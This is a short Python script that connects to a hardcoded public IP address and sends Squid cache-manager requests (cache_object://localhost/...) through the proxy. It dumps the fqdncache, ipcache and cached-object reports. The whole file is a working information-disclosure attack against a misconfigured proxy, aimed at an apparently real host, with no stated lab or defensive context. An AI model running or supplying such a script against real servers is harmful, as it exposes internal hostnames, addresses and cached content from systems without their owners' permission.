import socket
def mgr(what, ip='52.49.32.208', timeout=8, maxread=500000):
    s=socket.create_connection((ip,80),timeout=3); s.settimeout(timeout)
    s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'%what).encode())
    d=b''
    while True:
        x=s.recv(65536)
        if not x: break
        d+=x
        if len(d)>maxread: break
    s.close()
    return d.split(b'\r\n\r\n',1)[1] if b'\r\n\r\n' in d else d
for w in ['fqdncache','ipcache','objects']:
    b=mgr(w); s=b.decode('utf8','replace')
    print('==',w,'len',len(b),'lines',s.count('\n'))
    print(s[:1500].replace('\t',' '))
    print('--- taillines')
    print(s[-800:].replace('\t',' '))
